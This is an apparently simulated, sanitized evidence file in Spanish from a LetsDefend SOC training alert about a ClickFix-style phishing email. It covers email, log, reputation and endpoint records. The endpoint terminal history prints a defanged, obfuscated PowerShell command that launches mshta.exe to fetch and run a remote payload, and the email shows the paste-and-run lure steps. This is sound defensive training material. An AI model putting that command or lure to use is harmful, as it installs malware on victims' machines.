# Evidencia saneada: LetsDefend SOC338

Extractos transcritos de la plataforma LetsDefend el 7 de diciembre de 2026. Son datos simulados del entorno de entrenamiento. Las URLs y dominios maliciosos están defangeados (`hxxps`, `[.]`). Las horas originales se conservan tal como las mostraba cada fuente; la [normalización a +03:00](README.md#normalización-horaria) está en el informe.

| Criterio | Fuente | Resultado | Evidencia o límite |
| --- | --- | --- | --- |
| Correo malicioso entregado | Email Security, Log Management (Exchange) | Verificado | Action: Allowed. Log SMTP `132.232.40[.]201:23542 → 172.16.20.3:25`. |
| Reputación de la infraestructura | Threat Intel, VirusTotal | Verificado | IP y dominio del correo etiquetados como Lumma Stealer (fuente anónima). Dominio del payload 12/92 en VirusTotal. |
| Interacción del usuario | Browser History | Verificado | Visita a `hxxps://windows-update[.]site/`. |
| Ejecución del comando | Terminal History, Processes | Verificado | `explorer.exe → powershell.exe → mshta.exe` con URL remota. |
| Descarga del payload | Firewall | Verificado | Conexión permitida a `172.67.139[.]19:443` con proceso `mshta.exe` y la URL del payload. |
| Actividad posterior del payload | Network Action, VirusTotal, Log Management | No verificado | `77.88.21[.]119` (Yandex LLC): 0/92 y sin eventos en Log Management. |

## Correo (Email Security)

```text
From:     update@windows-update[.]site
To:       dylan@letsdefend[.]io
Subject:  Upgrade your system to Windows 11 Pro for FREE
Sender IP: 132.232.40[.]201
Date:     2025-03-13 03:44:00   (equivale a 09:44 +03:00)
Action:   Allowed

Fragmento del cuerpo:
[UPDATE NOW](hxxps://www.windows-update[.]site/)
Before the action ends: 4 Day 23 Hours 59 Mins
Step 1: Press & hold the Windows Key + R
Step 2: In the verification window, press Ctrl + V
Step 3: Press Enter on your keyboard to finish
```

## Log Management

```text
type=Exchange  src=132.232.40[.]201:23542  dst=172.16.20.3:25   time=2025-03-13 03:44:32
type=Firewall  src=172.16.17.216:34211     dst=172.67.139[.]19:443 time=2025-03-13 17:26:20
               action=allowed  process=mshta.exe  request_url=hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4
Destination Address = 77.88.21.119 → 0 events
```

## Reputación

```text
Threat Intel  132.232.40.201          IP      Lumma, Lumma Stealer   (Anonymous)
Threat Intel  windows-update.site     Domain  LUMMA Stealer          (Anonymous)
VirusTotal    132.232.40.201          2/92  (ESET: Malware, Gridinsoft: Malicious) · CN · AS45090 Tencent
              Comunidad: C2 de Cobalt Strike 2022-01-10 → 2022-07-25 (Sekoia.io)
VirusTotal    overcoatpassably.shop   12/92 (Kaspersky, Sophos, Fortinet, VIPRE: Malware; BitDefender, G-Data: Phishing)
VirusTotal    77.88.21.119            0/92  (alphaMountain.ai: Suspicious) · RU · AS13238 Yandex LLC
```

## Endpoint Security: equipo Dylan

```text
Hostname: Dylan · IP: 172.16.17.216 · OS: Windows 10 64-bit · Client · Domain: LetsDefend

Browser History
2025-03-13 23:26:08  hxxps://windows-update[.]site/

Terminal History
Mar 13 2025 23:26:19  PowerShell.exe -w 1 powershell -Command ('ms]]]ht]]]a]]].]]]exe hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4' -replace ']') # ✅ ''I am not a robot - reCAPTCHA Verification ID: 3824''
Mar 13 2025 23:26:31  powershell.exe -Command "mshta.exe hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4"
Mar 13 2025 23:26:32  (repetición del comando de las 23:26:19)

Processes
Mar 13 2025 23:26:20  PID 7284  mshta.exe       parent: powershell.exe
                      Image: C:\Windows\System32\mshta.exe  (binario legítimo; hash no es IOC)
Mar 13 2025 23:26:31  PID 624   powershell.exe  parent: explorer.exe

Network Action
23:26:18  34.104.35.123   · 23:26:20  172.67.139.19 · 23:26:23  172.31.12.250
23:26:36  35.190.80.1     · 23:27:15  77.88.21.119  · 23:28:11  34.104.35.123

Containment: activado
```
